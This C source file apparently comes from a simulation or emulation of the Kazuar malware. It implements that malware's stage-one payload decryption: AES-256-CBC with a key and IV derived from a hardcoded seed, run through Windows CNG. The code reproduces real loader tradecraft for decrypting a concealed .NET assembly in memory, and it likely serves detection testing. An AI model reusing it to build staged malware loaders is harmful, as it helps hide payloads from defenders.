// decrypt_payload.c — Stage 1 Payload Decryption
// Kazuar decrypts the .NET COM assembly (jtjdypzmb.yqg) in memory
// Cipher: AES-256-CBC, Key = SHA256(seed), IV = MD5(seed)
// Seed: "2337973361"
// After decrypt: raw inflate (zlib decompress)
// Uses Windows CNG (bcrypt.h) — no OpenSSL dependency
#include "global.h"

#ifdef ENABLE_DECRYPT_PAYLOAD

#include <bcrypt.h>
#pragma comment(lib, "bcrypt.lib")

#define SIM_SEED "2337973361"

static BOOL DeriveKeyAndIV(const char* seed, BYTE* pKey, DWORD cbKey, BYTE* pIV, DWORD cbIV) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    BOOL ok = FALSE;
    DWORD cbSeed = (DWORD)strlen(seed);

    // Key = SHA-256(seed)
    if (FAILED(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0))) goto done;
    if (FAILED(BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0))) goto done;
    if (FAILED(BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0))) goto done;
    if (FAILED(BCryptFinishHash(hHash, pKey, cbKey, 0))) goto done;
    BCryptDestroyHash(hHash); hHash = NULL;
    BCryptCloseAlgorithmProvider(hAlg, 0); hAlg = NULL;

    // IV = MD5(seed)
    if (FAILED(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_MD5_ALGORITHM, NULL, 0))) goto done;
    if (FAILED(BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0))) goto done;
    if (FAILED(BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0))) goto done;
    if (FAILED(BCryptFinishHash(hHash, pIV, cbIV, 0))) goto done;
    ok = TRUE;

done:
    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

BOOL DecryptPayloadFile(LPCWSTR wszInputPath, BYTE** ppDecrypted, DWORD* pcbDecrypted) {
    DebugLog("[Decrypt] Reading encrypted payload file");
    *ppDecrypted = NULL;
    *pcbDecrypted = 0;

    HANDLE hFile = CreateFileW(wszInputPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        DebugLog("[-] Failed to open encrypted file");
        return FALSE;
    }

    DWORD cbFile = GetFileSize(hFile, NULL);
    if (cbFile == INVALID_FILE_SIZE || cbFile == 0) { CloseHandle(hFile); return FALSE; }

    BYTE* pEncrypted = (BYTE*)HeapAlloc(GetProcessHeap(), 0, cbFile);
    DWORD cbRead;
    ReadFile(hFile, pEncrypted, cbFile, &cbRead, NULL);
    CloseHandle(hFile);

    // Derive key and IV from seed
    BYTE key[32], iv[16];
    if (!DeriveKeyAndIV(SIM_SEED, key, 32, iv, 16)) {
        DebugLog("[-] Key derivation failed");
        HeapFree(GetProcessHeap(), 0, pEncrypted);
        return FALSE;
    }

    DebugLog("[Decrypt] Key = SHA256(seed), IV = MD5(seed) — derived");

    // AES-256-CBC decrypt
    BCRYPT_ALG_HANDLE hAes = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    BOOL ok = FALSE;

    if (FAILED(BCryptOpenAlgorithmProvider(&hAes, BCRYPT_AES_ALGORITHM, NULL, 0))) goto cleanup;
    if (FAILED(BCryptSetProperty(hAes, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                                  sizeof(BCRYPT_CHAIN_MODE_CBC), 0))) goto cleanup;
    if (FAILED(BCryptGenerateSymmetricKey(hAes, &hKey, NULL, 0, key, 32, 0))) goto cleanup;

    DWORD cbPlaintext = 0;
    BYTE ivCopy[16];
    memcpy(ivCopy, iv, 16);

    if (FAILED(BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, NULL, 0, &cbPlaintext, BCRYPT_BLOCK_PADDING)))
        goto cleanup;

    *ppDecrypted = (BYTE*)HeapAlloc(GetProcessHeap(), 0, cbPlaintext);
    memcpy(ivCopy, iv, 16);

    if (FAILED(BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, *ppDecrypted, cbPlaintext, pcbDecrypted, BCRYPT_BLOCK_PADDING))) {
        HeapFree(GetProcessHeap(), 0, *ppDecrypted);
        *ppDecrypted = NULL;
        goto cleanup;
    }

    CHAR msg[128];
    _snprintf_s(msg, sizeof(msg), _TRUNCATE, "[Decrypt] Decrypted %u bytes → %u bytes plaintext", cbFile, *pcbDecrypted);
    DebugLog(msg);
    ok = TRUE;

cleanup:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAes) BCryptCloseAlgorithmProvider(hAes, 0);
    HeapFree(GetProcessHeap(), 0, pEncrypted);
    return ok;
}

void FreeDecryptedPayload(BYTE* pDecrypted) {
    if (pDecrypted) HeapFree(GetProcessHeap(), 0, pDecrypted);
}

#endif // ENABLE_DECRYPT_PAYLOAD
